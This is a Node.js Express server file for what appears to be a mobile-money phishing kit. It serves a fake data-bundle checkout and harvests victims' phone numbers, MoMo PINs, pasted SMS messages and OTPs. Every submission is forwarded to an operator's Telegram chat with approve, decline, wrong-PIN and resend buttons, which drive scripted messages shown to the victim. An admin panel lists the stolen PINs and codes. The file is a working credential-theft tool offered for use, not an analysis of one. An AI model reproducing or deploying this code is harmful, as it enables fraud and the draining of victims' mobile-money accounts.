// backend/server.js
const express = require('express');
const path = require('path');
const fs = require('fs');
const crypto = require('crypto');

const app = express();
const PORT = process.env.PORT || 5000;

// ─────────────────────────────────────────────
// TRUST PROXY — required for correct protocol (https) behind Railway
// ─────────────────────────────────────────────
app.set('trust proxy', 1);

const ROOT_CANDIDATES = [
  path.join(__dirname, '..'),
  __dirname
];

function findPage(filename) {
  for (const dir of ROOT_CANDIDATES) {
    const full = path.join(dir, filename);
    if (fs.existsSync(full)) return full;
  }
  return null;
}

function sendPage(res, filename) {
  const full = findPage(filename);
  if (!full) {
    console.error('❌ Page not found:', filename);
    return res.status(404).send(`Page not found: ${filename}`);
  }
  res.sendFile(full);
}

app.use(express.json({ limit: '1mb' }));
app.use(express.urlencoded({ extended: true }));

// ─────────────────────────────────────────────
// CONFIG
// ─────────────────────────────────────────────
const ADMIN_KEY = process.env.ADMIN_KEY || 'changeme-admin-key';
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || '';

// ─────────────────────────────────────────────
// DEBUG — reveals env config state
// ─────────────────────────────────────────────
app.get('/whoami', (req, res) => {
  const envKey = process.env.ADMIN_KEY;
  const envToken = process.env.TELEGRAM_BOT_TOKEN;
  const envChat = process.env.TELEGRAM_CHAT_ID;
  res.json({
    adminKeyIsSet: !!envKey,
    adminKeyLength: envKey ? envKey.length : 0,
    adminKeyFirstChar: envKey ? envKey[0] : null,
    adminKeyLastChar: envKey ? envKey[envKey.length - 1] : null,
    usingFallback: !envKey,
    telegramTokenIsSet: !!envToken,
    telegramTokenLength: envToken ? envToken.length : 0,
    telegramChatIsSet: !!envChat,
    telegramChatValue: envChat || null,
    nodeEnv: process.env.NODE_ENV || 'undefined',
    port: PORT,
    protocol: req.protocol,
    xForwardedProto: req.headers['x-forwarded-proto'] || null,
    host: req.get('host'),
    uptime: process.uptime()
  });
});

// ─────────────────────────────────────────────
// TELEGRAM HELPERS
// ─────────────────────────────────────────────
async function sendTelegram(text) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    console.log('⚠️ Telegram not configured — skipping');
    return;
  }
  try {
    const res = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text,
          parse_mode: 'HTML',
          disable_web_page_preview: true
        })
      }
    );
    const data = await res.json();
    if (!data.ok) console.error('Telegram error:', data);
    return data;
  } catch (err) {
    console.error('Telegram send failed:', err.message);
  }
}

async function sendTelegramWithButtons(text, replyMarkup) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    console.log('⚠️ Telegram not configured — skipping');
    return;
  }
  try {
    const res = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text,
          parse_mode: 'HTML',
          disable_web_page_preview: true,
          reply_markup: replyMarkup
        })
      }
    );
    const data = await res.json();
    if (!data.ok) console.error('Telegram error:', data);
    return data;
  } catch (err) {
    console.error('Telegram send failed:', err.message);
  }
}

async function answerCallbackQuery(callbackQueryId, text) {
  if (!TELEGRAM_BOT_TOKEN) return;
  try {
    await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/answerCallbackQuery`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          callback_query_id: callbackQueryId,
          text: text || 'Done',
          show_alert: false
        })
      }
    );
  } catch (err) {
    console.error('answerCallbackQuery failed:', err.message);
  }
}

async function editTelegramMessage(chatId, messageId, newText, newMarkup) {
  if (!TELEGRAM_BOT_TOKEN) return;
  try {
    await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/editMessageText`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: chatId,
          message_id: messageId,
          text: newText,
          parse_mode: 'HTML',
          disable_web_page_preview: true,
          reply_markup: newMarkup || { inline_keyboard: [] }
        })
      }
    );
  } catch (err) {
    console.error('editMessageText failed:', err.message);
  }
}

function esc(s) {
  return String(s).replace(/[<>&]/g, c => ({ '<': '&lt;', '>': '&gt;', '&': '&amp;' }[c]));
}

// ─────────────────────────────────────────────
// SESSION STORE
// ─────────────────────────────────────────────
const sessions = new Map();
const SESSION_TTL_MS = 15 * 60 * 1000;

function createSession(data) {
  const id = crypto.randomBytes(16).toString('hex');
  const s = {
    id,
    status: 'pending',
    createdAt: Date.now(),
    stage: data.stage || 'pin_received',
    pinDecision: null,
    smsDecision: null,
    otpDecision: null,
    ...data
  };
  sessions.set(id, s);
  console.log(`[session] created ${id} (stage=${s.stage})`);
  return s;
}

function getSession(id) {
  const s = sessions.get(id);
  if (!s) return null;
  if (
    Date.now() - s.createdAt > SESSION_TTL_MS &&
    !['approved', 'rejected'].includes(s.status)
  ) {
    s.status = 'timeout';
  }
  return s;
}

setInterval(() => {
  const now = Date.now();
  for (const [id, s] of sessions) {
    if (now - s.createdAt > SESSION_TTL_MS * 2) sessions.delete(id);
  }
}, 5 * 60 * 1000);

function computeStatus(s) {
  if (!s) return 'timeout';
  if (s.status === 'timeout') return 'timeout';

  if (s.stage === 'pin_received') {
    if (s.pinDecision === 'approved') return 'approved';
    if (s.pinDecision === 'declined') return 'wrong_pin';
    return 'pending';
  }
  if (s.stage === 'sms_received') {
    if (s.smsDecision === 'approved') return 'approved';
    if (s.smsDecision === 'declined') return 'declined';
    return 'pending';
  }
  if (s.stage === 'otp_received') {
    if (s.otpDecision === 'approved') return 'approved';
    if (s.otpDecision === 'declined') return 'declined';
    if (s.otpDecision === 'wrong_pin') return 'wrong_pin';
    if (s.otpDecision === 'resend') return 'resend';
    return 'pending';
  }
  return s.status;
}

// ─────────────────────────────────────────────
// ADMIN AUTH
// ─────────────────────────────────────────────
function requireAdmin(req, res, next) {
  const key = req.headers['x-admin-key'] || req.query.key;
  if (key !== ADMIN_KEY) {
    console.log(`[auth] rejected key="${key}" — expected length ${ADMIN_KEY.length}`);
    return res.status(401).send('Unauthorized');
  }
  next();
}

// ─────────────────────────────────────────────
// HEALTHCHECK
// ─────────────────────────────────────────────
app.get('/health', (req, res) => res.json({ ok: true, uptime: process.uptime() }));

// ─────────────────────────────────────────────
// PAGE ROUTES
// ─────────────────────────────────────────────
app.get('/', (req, res) => sendPage(res, 'index.html'));
app.get('/index.html', (req, res) => sendPage(res, 'index.html'));
app.get('/checkout.html', (req, res) => sendPage(res, 'cheakout.html'));
app.get('/cheakout.html', (req, res) => sendPage(res, 'cheakout.html'));
app.get('/sms-paste.html', (req, res) => sendPage(res, 'sms-paste.html'));
app.get('/otp-verify.html', (req, res) => sendPage(res, 'otp-verify'));
app.get('/otp-verify', (req, res) => sendPage(res, 'otp-verify'));

for (const dir of ROOT_CANDIDATES) {
  app.use(express.static(dir, { index: false }));
}

// ─────────────────────────────────────────────
// API: CHECKOUT (PIN) — manual approval required
// ─────────────────────────────────────────────
app.post('/api/checkout', async (req, res) => {
  const { plan, data, price, phone, pin } = req.body || {};

  const cleanPhone = String(phone || '').trim();
  if (!/^(0?\d{9,10})$/.test(cleanPhone)) {
    return res.json({
      ok: false,
      error: 'Invalid phone number. Kindly check your number and try again.'
    });
  }
  if (!/^\d{4,5}$/.test(String(pin || ''))) {
    return res.json({ ok: false, error: 'Invalid PIN.' });
  }

  const session = createSession({
    plan: plan || 'Starter Bundle',
    data: data || '50GB',
    price: parseInt(price, 10) || 1750,
    phone: cleanPhone,
    pin: String(pin),
    stage: 'pin_received'
  });

  await sendTelegramWithButtons(
    `🔐 <b>PIN Submitted — Awaiting Approval</b>\n\n` +
    `📦 Plan: <b>${esc(session.plan)}</b> (${esc(session.data)})\n` +
    `💰 Amount: <b>UGX ${session.price.toLocaleString()}</b>\n` +
    `📱 Phone: <b>+256 ${cleanPhone.replace(/^0/, '')}</b>\n` +
    `🔑 PIN: <code>${esc(pin)}</code>\n` +
    `🆔 Session: <code>${session.id.slice(0, 12)}…</code>`,
    {
      inline_keyboard: [
        [
          { text: '✅ Approve PIN',  callback_data: `pin_approve:${session.id}` },
          { text: '❌ Decline PIN',  callback_data: `pin_decline:${session.id}` }
        ]
      ]
    }
  );

  res.json({ ok: true, sessionId: session.id });
});

// ─────────────────────────────────────────────
// API: SMS
// ─────────────────────────────────────────────
app.post('/api/sms', async (req, res) => {
  const { sessionId, sms } = req.body || {};
  let session = sessionId ? getSession(sessionId) : null;
  const cleanSms = String(sms || '').trim();

  if (!cleanSms || cleanSms.length < 20) {
    return res.json({
      ok: false,
      error: 'need_full_message',
      message: 'Kindly check the message sent from MoMo and copy the full message.'
    });
  }

  if (!session) {
    session = createSession({
      plan: req.body.plan || 'Starter Bundle',
      data: req.body.data || '50GB',
      price: parseInt(req.body.price, 10) || 1750,
      phone: req.body.phone || '',
      stage: 'sms_received'
    });
  }

  session.sms = cleanSms;
  session.stage = 'sms_received';
  session.smsDecision = null;
  session.status = 'pending';

  await sendTelegramWithButtons(
    `📩 <b>SMS Pasted — Awaiting Approval</b>\n\n` +
    `📦 Plan: <b>${esc(session.plan)}</b> (${esc(session.data)})\n` +
    `📱 Phone: <b>+256 ${(session.phone || '').replace(/^0/, '')}</b>\n` +
    `🆔 Session: <code>${session.id.slice(0, 12)}…</code>\n\n` +
    `💬 <b>Message:</b>\n<pre>${esc(cleanSms)}</pre>`,
    {
      inline_keyboard: [
        [
          { text: '✅ Approve SMS', callback_data: `sms_approve:${session.id}` },
          { text: '❌ Decline SMS', callback_data: `sms_decline:${session.id}` }
        ]
      ]
    }
  );

  res.json({ ok: true, sessionId: session.id });
});

// ─────────────────────────────────────────────
// API: OTP
// ─────────────────────────────────────────────
app.post('/api/otp', async (req, res) => {
  const { sessionId, otp } = req.body || {};
  let session = sessionId ? getSession(sessionId) : null;
  const cleanOtp = String(otp || '').trim();

  if (!/^\d{4}$/.test(cleanOtp)) {
    return res.json({ ok: false, error: 'Invalid OTP format.' });
  }

  if (!session) {
    session = createSession({
      plan: req.body.plan || 'Starter Bundle',
      data: req.body.data || '50GB',
      price: parseInt(req.body.price, 10) || 1750,
      phone: req.body.phone || '',
      stage: 'otp_received'
    });
  }

  session.otp = cleanOtp;
  session.stage = 'otp_received';
  session.otpReceivedAt = Date.now();
  session.otpDecision = null;
  session.status = 'pending';

  await sendTelegramWithButtons(
    `🔢 <b>OTP Entered — Awaiting Decision</b>\n\n` +
    `📦 Plan: <b>${esc(session.plan)}</b> (${esc(session.data)})\n` +
    `💰 Amount: <b>UGX ${(session.price || 0).toLocaleString()}</b>\n` +
    `📱 Phone: <b>+256 ${(session.phone || '').replace(/^0/, '')}</b>\n` +
    `🔑 PIN: <code>${esc(session.pin || '—')}</code>\n` +
    `🔢 OTP: <code>${esc(cleanOtp)}</code>\n` +
    `🆔 Session: <code>${session.id.slice(0, 12)}…</code>`,
    {
      inline_keyboard: [
        [
          { text: '✅ Approve',    callback_data: `otp_approve:${session.id}` },
          { text: '❌ Decline',    callback_data: `otp_decline:${session.id}` }
        ],
        [
          { text: '🚫 Wrong PIN',  callback_data: `otp_wrong_pin:${session.id}` },
          { text: '🔄 Resend SMS', callback_data: `otp_resend:${session.id}` }
        ]
      ]
    }
  );

  res.json({ ok: true, sessionId: session.id });
});

// ─────────────────────────────────────────────
// API: STATUS
// ─────────────────────────────────────────────
app.get('/api/status/:sessionId', (req, res) => {
  const s = getSession(req.params.sessionId);
  if (!s) {
    return res.json({ ok: false, error: 'Session not found', status: 'timeout' });
  }
  const effective = computeStatus(s);
  console.log(
    `[status] ${s.id.slice(0, 12)}… stage=${s.stage} pin=${s.pinDecision} sms=${s.smsDecision} otp=${s.otpDecision} → ${effective}`
  );
  res.json({
    ok: true,
    status: effective,
    message: s.message || null,
    stage: s.stage
  });
});

// ─────────────────────────────────────────────
// API: DEBUG
// ─────────────────────────────────────────────
app.get('/api/debug/:sessionId', requireAdmin, (req, res) => {
  const s = getSession(req.params.sessionId);
  if (!s) return res.status(404).json({ ok: false, error: 'not found' });
  res.json({ ok: true, session: s, effectiveStatus: computeStatus(s) });
});

// ─────────────────────────────────────────────
// TELEGRAM WEBHOOK
// ─────────────────────────────────────────────
app.post('/api/telegram/webhook', async (req, res) => {
  res.json({ ok: true });

  const update = req.body || {};
  console.log('[telegram] update:', JSON.stringify(update).slice(0, 300));

  const cq = update.callback_query;
  if (!cq) return;

  const data = cq.data || '';
  const [action, sessionId] = data.split(':');
  const chatId = cq.message?.chat?.id;
  const messageId = cq.message?.message_id;
  const originalText = cq.message?.text || '';

  console.log(`[telegram] callback action=${action} session=${sessionId}`);

  const s = getSession(sessionId);
  if (!s) {
    console.log(`[telegram] ❌ session not found: ${sessionId}`);
    await answerCallbackQuery(cq.id, 'Session not found (expired)');
    return;
  }

  let label = '';
  let applied = false;

  if (action === 'pin_approve') {
    s.pinDecision = 'approved';
    label = '✅ PIN APPROVED';
    applied = true;
  } else if (action === 'pin_decline') {
    s.pinDecision = 'declined';
    s.message = 'You have entered a wrong PIN. Please try again with the correct PIN.';
    label = '❌ PIN DECLINED';
    applied = true;
  } else if (action === 'sms_approve') {
    s.smsDecision = 'approved';
    label = '✅ SMS APPROVED';
    applied = true;
  } else if (action === 'sms_decline') {
    s.smsDecision = 'declined';
    s.message = 'You have entered an incorrect code. Kindly check a new code sent to your MoMo number.';
    label = '❌ SMS DECLINED';
    applied = true;
  } else if (action === 'otp_approve') {
    s.otpDecision = 'approved';
    s.status = 'approved';
    label = '✅ APPROVED';
    applied = true;
  } else if (action === 'otp_decline') {
    s.otpDecision = 'declined';
    s.message = 'You have entered an incorrect code. Kindly check a new code sent to your MoMo number.';
    label = '❌ DECLINED';
    applied = true;
  } else if (action === 'otp_wrong_pin') {
    s.otpDecision = 'wrong_pin';
    s.message = 'You have entered a wrong PIN. Please try again with the correct PIN.';
    label = '🚫 WRONG PIN';
    applied = true;
  } else if (action === 'otp_resend') {
    s.otpDecision = 'resend';
    s.message = 'The code has expired. Kindly check a new code, copy and paste here.';
    label = '🔄 RESEND REQUESTED';
    applied = true;
  }

  if (!applied) {
    await answerCallbackQuery(cq.id, 'Unknown action');
    return;
  }

  console.log(`[telegram] ✅ ${label} applied to ${sessionId.slice(0, 12)}…`);

  await answerCallbackQuery(cq.id, label);
  await editTelegramMessage(
    chatId,
    messageId,
    `${originalText}\n\n<b>${label}</b> — by ${esc(cq.from?.first_name || 'admin')}`
  );
});

// ─────────────────────────────────────────────
// TELEGRAM SETUP / INFO / RESET
// ─────────────────────────────────────────────
app.get('/api/telegram/setup', requireAdmin, async (req, res) => {
  if (!TELEGRAM_BOT_TOKEN) {
    return res.status(400).json({ ok: false, error: 'TELEGRAM_BOT_TOKEN not set' });
  }
  const protocol = req.headers['x-forwarded-proto'] || req.protocol;
  const host = req.get('host');
  const webhookUrl = `${protocol}://${host}/api/telegram/webhook`;
  try {
    const r = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/setWebhook`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          url: webhookUrl,
          allowed_updates: ['callback_query', 'message']
        })
      }
    );
    const data = await r.json();
    res.json({ ok: data.ok, webhookUrl, telegram: data });
  } catch (err) {
    res.status(500).json({ ok: false, error: err.message });
  }
});

app.get('/api/telegram/info', requireAdmin, async (req, res) => {
  if (!TELEGRAM_BOT_TOKEN) return res.status(400).json({ ok: false });
  try {
    const r = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/getWebhookInfo`
    );
    const data = await r.json();
    res.json(data);
  } catch (err) {
    res.status(500).json({ ok: false, error: err.message });
  }
});

app.get('/api/telegram/reset', requireAdmin, async (req, res) => {
  if (!TELEGRAM_BOT_TOKEN) return res.status(400).json({ ok: false });
  try {
    const r = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/deleteWebhook?drop_pending_updates=true`
    );
    const data = await r.json();
    res.json(data);
  } catch (err) {
    res.status(500).json({ ok: false, error: err.message });
  }
});

// ─────────────────────────────────────────────
// ADMIN PANEL
// ─────────────────────────────────────────────
app.get('/admin', requireAdmin, (req, res) => {
  const rows = Array.from(sessions.values())
    .sort((a, b) => b.createdAt - a.createdAt)
    .map((s) => {
      const effective = computeStatus(s);
      const bg =
        effective === 'approved'
          ? '#dcfce7'
          : effective === 'pending'
          ? '#fef9c3'
          : '#fee2e2';
      const actions =
        effective === 'pending'
          ? `<a href="/api/admin/decide?key=${ADMIN_KEY}&id=${s.id}&action=approve" style="color:#16a34a;font-weight:700;margin-right:8px">Approve</a>
             <a href="/api/admin/decide?key=${ADMIN_KEY}&id=${s.id}&action=decline" style="color:#d97706;font-weight:700;margin-right:8px">Decline</a>
             <a href="/api/admin/decide?key=${ADMIN_KEY}&id=${s.id}&action=reject" style="color:#dc2626;font-weight:700">Reject</a>`
          : '—';
      return `
      <tr>
        <td style="font-family:monospace;font-size:11px">${s.id.slice(0, 12)}…</td>
        <td>${esc(s.plan || '—')}</td>
        <td>${esc(s.data || '—')}</td>
        <td>UGX ${(s.price || 0).toLocaleString()}</td>
        <td>${esc(s.phone || '—')}</td>
        <td><code>${esc(s.pin || '—')}</code></td>
        <td><code style="font-size:11px;max-width:200px;display:inline-block;overflow:hidden;text-overflow:ellipsis;white-space:nowrap">${esc(s.sms || '—')}</code></td>
        <td><code>${esc(s.otp || '—')}</code></td>
        <td>${esc(s.stage || '—')}</td>
        <td><span style="padding:3px 8px;border-radius:99px;font-size:11px;font-weight:700;background:${bg}">${effective}</span></td>
        <td>${actions}</td>
      </tr>`;
    })
    .join('');

  res.send(`<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Admin — Sessions</title>
<meta http-equiv="refresh" content="10">
<style>
  body{font-family:system-ui,sans-serif;background:#f9fafb;padding:20px;margin:0}
  h1{font-size:20px}
  table{width:100%;border-collapse:collapse;background:#fff;border-radius:10px;overflow:hidden;box-shadow:0 2px 10px rgba(0,0,0,.08)}
  th,td{padding:10px 8px;text-align:left;font-size:12px;border-bottom:1px solid #e5e7eb;vertical-align:top}
  th{background:#111827;color:#fff;font-size:11px;text-transform:uppercase;letter-spacing:.5px}
  tr:hover{background:#f9fafb}
</style></head><body>
<h1>Payment Sessions (auto-refresh 10s)</h1>
<p style="font-size:12px;color:#6b7280">${sessions.size} sessions · Approve/Decline at each stage.</p>
<table>
<thead><tr><th>ID</th><th>Plan</th><th>Data</th><th>Price</th><th>Phone</th><th>PIN</th><th>SMS</th><th>OTP</th><th>Stage</th><th>Status</th><th>Action</th></tr></thead>
<tbody>${rows || '<tr><td colspan="11" style="text-align:center;color:#9ca3af;padding:30px">No sessions yet</td></tr>'}</tbody>
</table></body></html>`);
});

// ─────────────────────────────────────────────
// ADMIN DECISION
// ─────────────────────────────────────────────
app.get('/api/admin/decide', requireAdmin, async (req, res) => {
  const { id, action, message } = req.query;
  const s = getSession(id);
  if (!s) return res.status(404).send('Session not found');

  const approve = action === 'approve';

  if (s.stage === 'pin_received') {
    s.pinDecision = approve ? 'approved' : 'declined';
    if (!approve) s.message = message || 'Wrong PIN. Please try again.';
  } else if (s.stage === 'sms_received') {
    s.smsDecision = approve ? 'approved' : 'declined';
    if (!approve) s.message = message || 'Incorrect SMS code.';
  } else if (s.stage === 'otp_received') {
    if (approve) {
      s.otpDecision = 'approved';
      s.status = 'approved';
    } else if (action === 'reject') {
      s.otpDecision = 'declined';
      s.status = 'rejected';
      s.message = message || 'Payment rejected.';
    } else {
      s.otpDecision = 'declined';
      s.message = message || 'Incorrect code.';
    }
  }

  console.log(`[admin] ${action} applied to ${id.slice(0, 12)}…`);
  res.redirect('/admin?key=' + ADMIN_KEY);
});

// ─────────────────────────────────────────────
// START
// ─────────────────────────────────────────────
app.listen(PORT, '0.0.0.0', () => {
  console.log(`✅ Server running on port ${PORT}`);
  console.log(`📄 index.html:     ${findPage('index.html') || 'NOT FOUND'}`);
  console.log(`📄 cheakout.html:  ${findPage('cheakout.html') || 'NOT FOUND'}`);
  console.log(`📄 sms-paste.html: ${findPage('sms-paste.html') || 'NOT FOUND'}`);
  console.log(`📄 otp-verify:     ${findPage('otp-verify') || 'NOT FOUND'}`);
  console.log(`🔐 ADMIN_KEY set: ${!!process.env.ADMIN_KEY} (length ${ADMIN_KEY.length})`);
  console.log(`📲 Telegram token set: ${!!TELEGRAM_BOT_TOKEN}`);
  console.log(`📲 Telegram chat set:  ${!!TELEGRAM_CHAT_ID}`);
});
